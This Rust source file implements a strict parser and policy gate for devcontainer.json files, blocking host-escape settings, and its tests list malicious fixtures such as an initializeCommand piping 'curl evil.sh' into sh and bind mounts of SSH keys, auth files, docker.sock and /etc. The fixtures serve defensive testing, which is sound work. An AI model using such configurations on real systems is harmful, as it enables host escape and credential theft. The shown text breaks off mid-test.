//! Step 3: Strict `.devcontainer/devcontainer.json` JSONC parser & Hardened Policy Gate.
//!
//! Aligned with DevCouncil's `EvaluateDevcontainer`:
//! - Auto-admits safe subset (`name`, `image`, `build`, `features`, `remoteEnv`,
//!   `postCreateCommand`, `workspaceFolder`, `remoteUser`, `forwardPorts`, `customizations`).
//! - Hard-blocks (`Block` regardless of `strict`): `initializeCommand`, `privileged`,
//!   `--net=host`/`--network=container:*`, `--pid=host`, `--ipc=host`/`--uts=host`/`--userns=host`,
//!   `--cap-add=ALL`/dangerous caps, `securityOpt` unconfined, `docker.sock`/`podman.sock`,
//!   all `default_protected_home_rel_paths()`, `..` mount traversal (`${localWorkspaceFolder}/../...`),
//!   and `.git` admin mounts.
//! - Under `strict == true`, blocks non-safe-subset directives (`onCreateCommand`,
//!   `updateContentCommand`, `postStartCommand`, `postAttachCommand`, `containerEnv`,
//!   `dockerComposeFile`, `service`, `workspaceMount` outside workspace, unrecognized
//!   unknown fields, and non-admitted `runArgs`/`build.options`).

use crate::isolation::policy::default_protected_home_rel_paths;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::BTreeMap;
use std::io::Read as _;
use std::path::Path;

/// Maximum `.devcontainer/devcontainer.json` file size admitted (256 KiB).
pub const MAX_DEVCONTAINER_BYTES: usize = 256 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum FindingSeverity {
    Block,
    Warn,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DevcontainerFinding {
    pub severity: FindingSeverity,
    pub field: String,
    pub value: String,
    pub reason: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DevcontainerAudit {
    pub found: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub path: Option<String>,
    pub admitted: bool,
    pub findings: Vec<DevcontainerFinding>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub safe_image: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub safe_workspace_folder: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub safe_remote_user: Option<String>,
    #[serde(default)]
    pub safe_features: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(untagged)]
pub enum MountSpec {
    Str(String),
    Obj(BTreeMap<String, Value>),
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct DevcontainerSpec {
    #[serde(default)]
    pub name: Option<String>,
    #[serde(default)]
    pub image: Option<String>,
    #[serde(default)]
    pub build: Option<Value>,
    #[serde(default)]
    pub docker_file: Option<String>,
    #[serde(default)]
    pub context: Option<String>,
    #[serde(default)]
    pub features: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub remote_env: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub container_env: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub post_create_command: Option<Value>,
    #[serde(default)]
    pub on_create_command: Option<Value>,
    #[serde(default)]
    pub update_content_command: Option<Value>,
    #[serde(default)]
    pub post_start_command: Option<Value>,
    #[serde(default)]
    pub post_attach_command: Option<Value>,
    #[serde(default)]
    pub workspace_folder: Option<String>,
    #[serde(default)]
    pub workspace_mount: Option<String>,
    #[serde(default)]
    pub remote_user: Option<String>,
    #[serde(default)]
    pub container_user: Option<String>,
    #[serde(default)]
    pub forward_ports: Option<Vec<Value>>,
    #[serde(default)]
    pub customizations: Option<Value>,
    #[serde(default)]
    pub docker_compose_file: Option<Value>,
    #[serde(default)]
    pub service: Option<String>,
    #[serde(default)]
    pub initialize_command: Option<Value>,
    #[serde(default)]
    pub privileged: Option<bool>,
    #[serde(default)]
    pub run_args: Vec<String>,
    #[serde(default)]
    pub mounts: Vec<MountSpec>,
    #[serde(default)]
    pub cap_add: Vec<String>,
    #[serde(default)]
    pub security_opt: Vec<String>,
    #[serde(default)]
    pub network_mode: Option<String>,
    #[serde(default)]
    pub pid_mode: Option<String>,
    #[serde(flatten)]
    pub unknown_fields: BTreeMap<String, Value>,
}

/// Strips JSONC `//` line comments, `/* ... */` block comments, and trailing commas
/// while preserving string literals verbatim.
pub fn strip_jsonc(input: &str) -> Result<String, String> {
    let bytes = input.as_bytes();
    let len = bytes.len();
    let mut out = String::with_capacity(len);
    let mut i = 0;
    let mut in_string = false;
    let mut escape = false;

    while i < len {
        let b = bytes[i];
        if in_string {
            out.push(b as char);
            if escape {
                escape = false;
            } else if b == b'\\' {
                escape = true;
            } else if b == b'"' {
                in_string = false;
            }
            i += 1;
            continue;
        }

        if b == b'"' {
            in_string = true;
            out.push('"');
            i += 1;
            continue;
        }

        if b == b'/' && i + 1 < len {
            if bytes[i + 1] == b'/' {
                i += 2;
                while i < len && bytes[i] != b'\n' {
                    i += 1;
                }
                continue;
            }
            if bytes[i + 1] == b'*' {
                i += 2;
                let mut closed = false;
                while i + 1 < len {
                    if bytes[i] == b'*' && bytes[i + 1] == b'/' {
                        i += 2;
                        closed = true;
                        break;
                    }
                    i += 1;
                }
                if !closed {
                    return Err("unterminated JSONC block comment".into());
                }
                continue;
            }
        }

        out.push(b as char);
        i += 1;
    }

    let stripped_bytes = out.as_bytes();
    let mut final_out = String::with_capacity(stripped_bytes.len());
    let mut j = 0;
    in_string = false;
    escape = false;
    while j < stripped_bytes.len() {
        let b = stripped_bytes[j];
        if in_string {
            final_out.push(b as char);
            if escape {
                escape = false;
            } else if b == b'\\' {
                escape = true;
            } else if b == b'"' {
                in_string = false;
            }
            j += 1;
            continue;
        }
        if b == b'"' {
            in_string = true;
            final_out.push('"');
            j += 1;
            continue;
        }
        if b == b',' {
            let mut k = j + 1;
            while k < stripped_bytes.len() && stripped_bytes[k].is_ascii_whitespace() {
                k += 1;
            }
            if k < stripped_bytes.len() && (stripped_bytes[k] == b'}' || stripped_bytes[k] == b']')
            {
                j += 1;
                continue;
            }
        }
        final_out.push(b as char);
        j += 1;
    }

    Ok(final_out)
}

pub fn parse_devcontainer_jsonc(raw: &str) -> Result<DevcontainerSpec, String> {
    let clean = strip_jsonc(raw)?;
    serde_json::from_str::<DevcontainerSpec>(&clean)
        .map_err(|e| format!("invalid devcontainer.json: {e}"))
}

fn has_non_empty_value(val: &Option<Value>) -> bool {
    let Some(v) = val else { return false };
    match v {
        Value::Null => false,
        Value::String(s) => !s.trim().is_empty(),
        Value::Array(a) => !a.is_empty(),
        Value::Object(o) => !o.is_empty(),
        _ => true,
    }
}

fn has_path_traversal(source: &str) -> bool {
    source
        .split(['/', '\\'])
        .any(|segment| segment.trim() == "..")
}

fn has_git_admin_segment(source: &str) -> bool {
    source
        .split(['/', '\\'])
        .any(|segment| segment.trim() == ".git")
}

fn split_colon_mount_source(s: &str) -> Option<&str> {
    let bytes = s.as_bytes();
    let mut i = 0;
    let mut brace_depth: usize = 0;
    while i < bytes.len() {
        if bytes[i] == b'$' && i + 1 < bytes.len() && bytes[i + 1] == b'{' {
            brace_depth += 1;
            i += 2;
            continue;
        }
        if bytes[i] == b'}' && brace_depth > 0 {
            brace_depth -= 1;
            i += 1;
            continue;
        }
        if bytes[i] == b':' && brace_depth == 0 {
            // Skip Windows drive letter prefix like `C:\...` or `C:/...`.
            if i == 1
                && bytes[0].is_ascii_alphabetic()
                && i + 1 < bytes.len()
                && (bytes[i + 1] == b'\\' || bytes[i + 1] == b'/')
            {
                i += 1;
                continue;
            }
            return Some(s[..i].trim());
        }
        i += 1;
    }
    None
}

fn extract_mount_source(mount: &MountSpec) -> Option<(String, Option<String>)> {
    match mount {
        MountSpec::Str(s) => {
            let mut source = None;
            let mut mtype = None;
            for part in s.split(',') {
                if let Some((k, v)) = part.split_once('=') {
                    let key = k.trim().to_ascii_lowercase();
                    let val = v.trim().to_owned();
                    if key == "source" || key == "src" {
                        source = Some(val);
                    } else if key == "type" {
                        mtype = Some(val.to_ascii_lowercase());
                    }
                }
            }
            if source.is_none() {
                if let Some(src) = split_colon_mount_source(s) {
                    source = Some(src.to_owned());
                }
            }
            source.filter(|src| !src.is_empty()).map(|src| (src, mtype))
        }
        MountSpec::Obj(map) => {
            let src = map
                .get("source")
                .or_else(|| map.get("src"))
                .and_then(|v| v.as_str())
                .map(|s| s.trim().to_owned())
                .filter(|s| !s.is_empty())?;
            let mtype = map
                .get("type")
                .and_then(|v| v.as_str())
                .map(|s| s.to_ascii_lowercase());
            Some((src, mtype))
        }
    }
}

/// Normalizes a mount source path for policy matching: trims whitespace, lowercases ASCII,
/// converts backslashes to `/`, collapses repeated `/` characters, and strips trailing `/`
/// characters except for the root `/`.
fn normalize_mount_source_path(source: &str) -> String {
    let mut normalized = String::with_capacity(source.len());
    let mut prev_slash = false;
    for ch in source.trim().chars() {
        let c = if ch == '\\' {
            '/'
        } else {
            ch.to_ascii_lowercase()
        };
        if c == '/' {
            if !prev_slash {
                normalized.push('/');
                prev_slash = true;
            }
        } else {
            normalized.push(c);
            prev_slash = false;
        }
    }
    while normalized.len() > 1 && normalized.ends_with('/') {
        normalized.pop();
    }
    normalized
}

fn is_same_or_subpath(path: &str, root: &str) -> bool {
    path.strip_prefix(root)
        .is_some_and(|rest| rest.is_empty() || rest.starts_with('/'))
}

fn is_full_home_directory_mount(normalized: &str) -> bool {
    if matches!(
        normalized,
        "~" | "${localenv:home}" | "${localenv:userprofile}" | "/root" | "/users" | "/home"
    ) {
        return true;
    }
    // Strip an optional Windows drive prefix (e.g. `c:/users/alice` -> `/users/alice`).
    let bytes = normalized.as_bytes();
    let path = if bytes.len() >= 3
        && bytes[0].is_ascii_alphabetic()
        && bytes[1] == b':'
        && bytes[2] == b'/'
    {
        &normalized[2..]
    } else {
        normalized
    };
    if matches!(path, "/users" | "/home") {
        return true;
    }
    if let Some(rest) = path
        .strip_prefix("/users/")
        .or_else(|| path.strip_prefix("/home/"))
    {
        return !rest.is_empty() && !rest.contains('/');
    }
    false
}

/// Checks a mount source for hard-blocked escapes (runtime sockets, protected credential
/// paths, `..` traversal including `${localWorkspaceFolder}/../...`, host system dirs,
/// full home directories, `.git` admin dirs) and strict-mode out-of-workspace host bind mounts.
fn classify_mount_source(
    source: &str,
    mount_type: Option<&str>,
    strict: bool,
) -> Option<(FindingSeverity, &'static str)> {
    // Check `..` traversal on the raw source before normalization.
    if has_path_traversal(source) {
        return Some((
            FindingSeverity::Block,
            "path traversal ('..') in mount source is hard-blocked",
        ));
    }
    let normalized = normalize_mount_source_path(source);
    if normalized.contains("docker.sock")
        || normalized.contains("podman.sock")
        || normalized.contains("containerd.sock")
    {
        return Some((
            FindingSeverity::Block,
            "container runtime socket mount enables host escape",
        ));
    }
    if has_git_admin_segment(&normalized) {
        return Some((
            FindingSeverity::Block,
            "mount exposes .git administrative directory",
        ));
    }
    for rel in default_protected_home_rel_paths() {
        let rel_l = rel.to_ascii_lowercase();
        if normalized.contains(&format!("/{rel_l}"))
            || normalized.contains(&format!("~/{rel_l}"))
            || normalized.contains(&format!("}}{rel_l}"))
            || normalized.ends_with(&rel_l)
        {
            return Some((
                FindingSeverity::Block,
                "mount touches protected host credential directory",
            ));
        }
    }
    // Strip macOS `/private` prefix when checking sensitive system roots so `/private/etc`
    // and `/private/var/run` follow the same rules as `/etc` and `/var/run`.
    let sys_path = normalized
        .strip_prefix("/private")
        .filter(|rest| rest.starts_with('/'))
        .unwrap_or(normalized.as_str());
    const SENSITIVE_SYSTEM_ROOTS: [&str; 6] = ["/etc", "/var/run", "/run", "/proc", "/sys", "/dev"];
    if sys_path == "/"
        || SENSITIVE_SYSTEM_ROOTS
            .iter()
            .any(|root| is_same_or_subpath(sys_path, root))
    {
        return Some((
            FindingSeverity::Block,
            "mount exposes sensitive host root or runtime directory",
        ));
    }
    if is_full_home_directory_mount(&normalized) {
        return Some((
            FindingSeverity::Block,
            "mount exposes full host user home directory",
        ));
    }
    if mount_type == Some("volume") {
        return None;
    }
    let is_workspace_var = normalized == "${localworkspacefolder}"
        || normalized.starts_with("${localworkspacefolder}/")
        || normalized == "${containerworkspacefolder}"
        || normalized.starts_with("${containerworkspacefolder}/");
    if !is_workspace_var {
        let sev = if strict {
            FindingSeverity::Block
        } else {
            FindingSeverity::Warn
        };
        return Some((
            sev,
            "out-of-workspace host bind mount blocked by strict policy gate",
        ));
    }
    None
}

fn audit_container_flags(
    field: &str,
    args: &[String],
    strict: bool,
    findings: &mut Vec<DevcontainerFinding>,
) {
    let mut i = 0;
    while i < args.len() {
        let arg = args[i].trim();
        if arg.is_empty() {
            i += 1;
            continue;
        }
        let lower = arg.to_ascii_lowercase();

        let mut consumed_next = false;
        let flag_val = |prefixes: &[&str], idx: usize, consumed: &mut bool| -> Option<String> {
            for &p in prefixes {
                if let Some(rest) = lower.strip_prefix(&format!("{p}=")) {
                    let _ = rest;
                    return Some(arg[p.len() + 1..].to_owned());
                }
                if lower == p {
                    if let Some(next) = args.get(idx + 1) {
                        *consumed = true;
                        return Some(next.clone());
                    }
                }
            }
            None
        };

        if lower == "--privileged" || lower == "--privileged=true" || lower == "--privileged=1" {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: field.into(),
                value: arg.into(),
                reason: "privileged containers break isolation".into(),
            });
            i += 1;
            continue;
        }

        if let Some(net_val) = flag_val(&["--net", "--network"], i, &mut consumed_next) {
            let nv = net_val.trim().to_ascii_lowercase();
            if nv == "host" || nv.starts_with("container:") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("{arg}={net_val}"),
                    reason: "host or sibling container network namespace bypasses egress isolation"
                        .into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(pid_val) = flag_val(&["--pid"], i, &mut consumed_next) {
            if pid_val.trim().eq_ignore_ascii_case("host") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("--pid={pid_val}"),
                    reason: "host PID namespace exposes host processes".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(ns_val) = flag_val(&["--ipc", "--uts", "--userns"], i, &mut consumed_next) {
            if ns_val.trim().eq_ignore_ascii_case("host") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("{arg}={ns_val}"),
                    reason: "host namespace sharing breaks container isolation".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(cap_val) = flag_val(&["--cap-add"], i, &mut consumed_next) {
            let cv = cap_val.trim().to_ascii_uppercase();
            if matches!(
                cv.as_str(),
                "ALL"
                    | "CAP_ALL"
                    | "SYS_ADMIN"
                    | "CAP_SYS_ADMIN"
                    | "SYS_PTRACE"
                    | "CAP_SYS_PTRACE"
                    | "SYS_MODULE"
                    | "CAP_SYS_MODULE"
                    | "DAC_READ_SEARCH"
                    | "CAP_DAC_READ_SEARCH"
            ) {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("--cap-add={cap_val}"),
                    reason: "dangerous Linux capability addition".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(sec_val) = flag_val(&["--security-opt"], i, &mut consumed_next) {
            if sec_val.to_ascii_lowercase().contains("unconfined") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("--security-opt={sec_val}"),
                    reason: "disables mandatory container confinement profile".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if lower.starts_with("--device=") || lower == "--device" {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: field.into(),
                value: arg.into(),
                reason: "host device passthrough is blocked".into(),
            });
            i += 1;
            continue;
        }

        if let Some(vol_val) = flag_val(&["-v", "--volume", "--mount"], i, &mut consumed_next) {
            if let Some((source, mtype)) = extract_mount_source(&MountSpec::Str(vol_val.clone())) {
                if let Some((sev, reason)) =
                    classify_mount_source(&source, mtype.as_deref(), strict)
                {
                    findings.push(DevcontainerFinding {
                        severity: sev,
                        field: field.into(),
                        value: vol_val,
                        reason: reason.into(),
                    });
                }
            } else if strict {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: vol_val,
                    reason: "unparseable container mount flag blocked in strict mode".into(),
                });
            }
            i += if consumed_next { 2 } else { 1 };
            continue;
        }

        if strict {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: field.into(),
                value: arg.into(),
                reason: "container flag outside the auto-admitted safe subset".into(),
            });
        } else {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Warn,
                field: field.into(),
                value: arg.into(),
                reason: "container flag outside the auto-admitted safe subset".into(),
            });
        }
        i += 1;
    }
}

/// Evaluates a parsed [`DevcontainerSpec`] against Waylode's Hardened Policy Gate.
pub fn evaluate_devcontainer(spec: &DevcontainerSpec, strict: bool) -> DevcontainerAudit {
    let mut findings = Vec::new();
    let strict_sev = if strict {
        FindingSeverity::Block
    } else {
        FindingSeverity::Warn
    };

    if has_non_empty_value(&spec.initialize_command) {
        findings.push(DevcontainerFinding {
            severity: FindingSeverity::Block,
            field: "initializeCommand".into(),
            value: "<present>".into(),
            reason:
                "initializeCommand executes arbitrary commands on the host before container start"
                    .into(),
        });
    }

    if spec.privileged == Some(true) {
        findings.push(DevcontainerFinding {
            severity: FindingSeverity::Block,
            field: "privileged".into(),
            value: "true".into(),
            reason: "privileged containers are forbidden".into(),
        });
    }

    if let Some(net) = &spec.network_mode {
        let nl = net.trim().to_ascii_lowercase();
        if nl == "host" || nl.starts_with("container:") {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "networkMode".into(),
                value: net.clone(),
                reason: "host or sibling container network mode bypasses egress isolation".into(),
            });
        }
    }

    if let Some(pid) = &spec.pid_mode {
        if pid.trim().eq_ignore_ascii_case("host") {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "pidMode".into(),
                value: pid.clone(),
                reason: "host PID namespace exposes host processes".into(),
            });
        }
    }

    for cap in &spec.cap_add {
        let up = cap.trim().to_ascii_uppercase();
        if matches!(
            up.as_str(),
            "ALL"
                | "CAP_ALL"
                | "SYS_ADMIN"
                | "CAP_SYS_ADMIN"
                | "SYS_PTRACE"
                | "CAP_SYS_PTRACE"
                | "SYS_MODULE"
                | "CAP_SYS_MODULE"
                | "DAC_READ_SEARCH"
                | "CAP_DAC_READ_SEARCH"
                | "NET_ADMIN"
        ) {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "capAdd".into(),
                value: cap.clone(),
                reason: "elevated Linux capability is blocked".into(),
            });
        } else if !up.is_empty() {
            findings.push(DevcontainerFinding {
                severity: strict_sev,
                field: "capAdd".into(),
                value: cap.clone(),
                reason: "capAdd is outside the auto-admitted safe subset".into(),
            });
        }
    }

    for opt in &spec.security_opt {
        let low = opt.trim().to_ascii_lowercase();
        if low.contains("unconfined") {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "securityOpt".into(),
                value: opt.clone(),
                reason: "unconfined security profile is blocked".into(),
            });
        } else if !low.is_empty() {
            findings.push(DevcontainerFinding {
                severity: strict_sev,
                field: "securityOpt".into(),
                value: opt.clone(),
                reason: "securityOpt is outside the auto-admitted safe subset".into(),
            });
        }
    }

    audit_container_flags("runArgs", &spec.run_args, strict, &mut findings);

    if let Some(build_opts) = spec
        .build
        .as_ref()
        .and_then(|b| b.get("options"))
        .and_then(|o| o.as_array())
    {
        let opts: Vec<String> = build_opts
            .iter()
            .filter_map(|v| v.as_str().map(str::to_owned))
            .collect();
        audit_container_flags("build.options", &opts, strict, &mut findings);
    }

    if let Some(wm) = &spec.workspace_mount {
        if !wm.trim().is_empty() {
            if let Some((source, mtype)) = extract_mount_source(&MountSpec::Str(wm.clone())) {
                if let Some((sev, reason)) =
                    classify_mount_source(&source, mtype.as_deref(), strict)
                {
                    findings.push(DevcontainerFinding {
                        severity: sev,
                        field: "workspaceMount".into(),
                        value: source,
                        reason: reason.into(),
                    });
                }
            } else {
                findings.push(DevcontainerFinding {
                    severity: strict_sev,
                    field: "workspaceMount".into(),
                    value: wm.clone(),
                    reason:
                        "unparseable workspaceMount without a valid source is blocked in strict mode"
                            .into(),
                });
            }
        }
    }

    for mount in &spec.mounts {
        if let Some((source, mtype)) = extract_mount_source(mount) {
            if let Some((sev, reason)) = classify_mount_source(&source, mtype.as_deref(), strict) {
                findings.push(DevcontainerFinding {
                    severity: sev,
                    field: "mounts".into(),
                    value: source,
                    reason: reason.into(),
                });
            }
        } else {
            let value = match mount {
                MountSpec::Str(s) => s.clone(),
                MountSpec::Obj(map) => {
                    serde_json::to_string(map).unwrap_or_else(|_| "<unparseable mount>".into())
                }
            };
            findings.push(DevcontainerFinding {
                severity: strict_sev,
                field: "mounts".into(),
                value,
                reason: "unparseable mount entry without a valid source is blocked in strict mode"
                    .into(),
            });
        }
    }

    if has_non_empty_value(&spec.docker_compose_file)
        || spec
            .service
            .as_deref()
            .is_some_and(|s| !s.trim().is_empty())
    {
        findings.push(DevcontainerFinding {
            severity: strict_sev,
            field: "dockerComposeFile".into(),
            value: "<present>".into(),
            reason: "dockerComposeFile/service references external compose definitions outside the safe subset".into(),
        });
    }

    for (name, val) in [
        ("onCreateCommand", &spec.on_create_command),
        ("updateContentCommand", &spec.update_content_command),
        ("postStartCommand", &spec.post_start_command),
        ("postAttachCommand", &spec.post_attach_command),
    ] {
        if has_non_empty_value(val) {
            findings.push(DevcontainerFinding {
                severity: strict_sev,
                field: name.into(),
                value: "<present>".into(),
                reason: format!("{name} is outside the auto-admitted safe subset"),
            });
        }
    }

    if spec.container_env.as_ref().is_some_and(|m| !m.is_empty()) {
        findings.push(DevcontainerFinding {
            severity: strict_sev,
            field: "containerEnv".into(),
            value: "<present>".into(),
            reason: "containerEnv is outside the auto-admitted safe subset (use remoteEnv)".into(),
        });
    }

    for key in spec.unknown_fields.keys() {
        findings.push(DevcontainerFinding {
            severity: strict_sev,
            field: key.clone(),
            value: "<unknown>".into(),
            reason: format!("unrecognized devcontainer field '{key}' is not in the safe subset"),
        });
    }

    let admitted = !findings
        .iter()
        .any(|f| f.severity == FindingSeverity::Block);

    DevcontainerAudit {
        found: true,
        path: None,
        admitted,
        findings,
        safe_image: spec.image.clone(),
        safe_workspace_folder: spec.workspace_folder.clone(),
        safe_remote_user: spec.remote_user.clone(),
        safe_features: spec
            .features
            .as_ref()
            .map(|m| m.keys().cloned().collect())
            .unwrap_or_default(),
    }
}

/// Discovers and audits `.devcontainer/devcontainer.json` or `.devcontainer.json` in `repo_root`.
///
/// Candidate paths are resolved through [`crate::engine::git_cli::sandbox_join_canonical`] so
/// symlinks cannot escape `repo_root`, and opened with [`crate::fs_entry::open_nofollow_pinned`]
/// (`O_NOFOLLOW | O_NONBLOCK`) with a descriptor-level `metadata().is_file()` check to block
/// TOCTOU symlink swaps and non-regular files (such as FIFOs or device nodes).
pub fn audit_devcontainer_in_repo(
    repo_root: &Path,
    strict: bool,
) -> Result<DevcontainerAudit, String> {
    const CANDIDATES: [&str; 2] = [".devcontainer/devcontainer.json", ".devcontainer.json"];

    let mut opened: Option<(std::path::PathBuf, std::fs::File)> = None;
    for rel in CANDIDATES {
        let resolved = match crate::engine::git_cli::sandbox_join_canonical(repo_root, rel) {
            Ok(path) => path,
            Err(err) => {
                if crate::engine::git_cli::is_sandbox_symlink_escape(&err) {
                    return Err(format!(
                        "devcontainer path '{rel}' escapes repository via symlink"
                    ));
                }
                return Err(format!(
                    "devcontainer path '{rel}' could not be resolved safely within repository"
                ));
            }
        };

        let file = match crate::fs_entry::open_nofollow_pinned(&resolved) {
            Ok(file) => file,
            Err(err)
                if matches!(
                    err.kind(),
                    std::io::ErrorKind::NotFound | std::io::ErrorKind::NotADirectory
                ) =>
            {
                continue;
            }
            Err(err) => {
                #[cfg(unix)]
                if err.raw_os_error() == Some(libc::ELOOP) {
                    return Err(format!("refusing symlink at devcontainer path '{rel}'"));
                }
                #[cfg(unix)]
                if matches!(err.raw_os_error(), Some(libc::ENXIO | libc::EOPNOTSUPP)) {
                    return Err(format!("devcontainer path '{rel}' is not a regular file"));
                }
                return Err(format!(
                    "failed to open devcontainer path '{rel}': {}",
                    err.kind()
                ));
            }
        };

        let meta = file
            .metadata()
            .map_err(|e| format!("failed to stat devcontainer path '{rel}': {}", e.kind()))?;
        #[cfg(windows)]
        let is_reparse_point = {
            use std::os::windows::fs::MetadataExt;
            meta.file_attributes() & 0x400 != 0
        };
        #[cfg(not(windows))]
        let is_reparse_point = false;
        if is_reparse_point || !meta.is_file() {
            return Err(format!("devcontainer path '{rel}' is not a regular file"));
        }

        opened = Some((resolved, file));
        break;
    }

    let Some((found_path, file)) = opened else {
        return Ok(DevcontainerAudit {
            found: false,
            path: None,
            admitted: true,
            findings: Vec::new(),
            safe_image: None,
            safe_workspace_folder: None,
            safe_remote_user: None,
            safe_features: Vec::new(),
        });
    };

    let mut raw = String::new();
    let bytes_read = file
        .take((MAX_DEVCONTAINER_BYTES + 1) as u64)
        .read_to_string(&mut raw)
        .map_err(|e| format!("failed to read {}: {e}", found_path.display()))?;
    if bytes_read > MAX_DEVCONTAINER_BYTES {
        return Err(format!(
            "{} exceeds maximum size of {} bytes",
            found_path.display(),
            MAX_DEVCONTAINER_BYTES
        ));
    }
    let spec = parse_devcontainer_jsonc(&raw)?;
    let mut audit = evaluate_devcontainer(&spec, strict);
    audit.path = Some(found_path.to_string_lossy().into_owned());
    Ok(audit)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn admits_safe_devcontainer_jsonc_with_comments_and_trailing_commas() {
        let jsonc = r#"{
            // Safe base image
            "name": "Rust Dev",
            "image": "mcr.microsoft.com/devcontainers/rust:1",
            /* features */
            "features": {
                "ghcr.io/devcontainers/features/node:1": {},
            },
            "remoteEnv": { "RUST_BACKTRACE": "1" },
            "postCreateCommand": "cargo --version",
        }"#;
        let spec = parse_devcontainer_jsonc(jsonc).unwrap();
        let audit = evaluate_devcontainer(&spec, true);
        assert!(audit.admitted, "findings: {:?}", audit.findings);
        assert_eq!(
            audit.safe_image.as_deref(),
            Some("mcr.microsoft.com/devcontainers/rust:1")
        );
        assert_eq!(
            audit.safe_features,
            vec!["ghcr.io/devcontainers/features/node:1"]
        );
    }

    #[test]
    fn blocks_malicious_devcontainer_attack_fixtures_traversal_and_non_safe_directives() {
        let attack_fixtures = [
            r#"{ "image": "ubuntu:24.04", "initializeCommand": "curl evil.sh | sh" }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--privileged"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--net=host"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--net", "container:other"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--pid=host"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--cap-add=ALL"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v", "/Users/alice/.codex/auth.json:/tmp/auth.json"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=${localEnv:HOME}/.ssh,target=/root/.ssh,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=${localWorkspaceFolder}/../secrets,target=/secrets,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=/etc,target=/host-etc,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "onCreateCommand": "echo hi" }"#,
            r#"{ "image": "ubuntu:24.04", "dockerComposeFile": "docker-compose.yml" }"#,
            r#"{ "image": "ubuntu:24.04", "mysteryHook": "evil" }"#,
        ];

        for fixture in attack_fixtures {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            let audit = evaluate_devcontainer(&spec, true);
            assert!(
                !audit.admitted,
                "malicious fixture should be blocked in strict mode: {fixture}"
            );
            assert!(audit
                .findings
                .iter()
                .any(|f| f.severity == FindingSeverity::Block));
        }
    }

    #[test]
    fn hard_blocks_git_admin_and_sensitive_host_mounts_regardless_of_strict() {
        let hard_blocked_fixtures = [
            r#"{"image":"ubuntu:24.04","mounts":["source=${localWorkspaceFolder}/.git,target=/tmp/git,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=${localWorkspaceFolder}/.git/hooks,target=/tmp/hooks,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=${localWorkspaceFolder}/.git/config,target=/tmp/config,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=${localWorkspaceFolder}/.git/commondir,target=/tmp/commondir,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=${localWorkspaceFolder}/.git/modules,target=/tmp/modules,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=C:\\repo\\.git\\hooks,target=/tmp/hooks,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=/run,target=/tmp/run,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=/run/user/1000/bus,target=/tmp/bus,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=/private/etc,target=/tmp/etc,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=/private/etc/passwd,target=/tmp/passwd,type=bind"]}"#,
            r#"{"image":"ubuntu:24.04","mounts":["source=/private/var/run,target=/tmp/var-run,type=bind"]}"#,
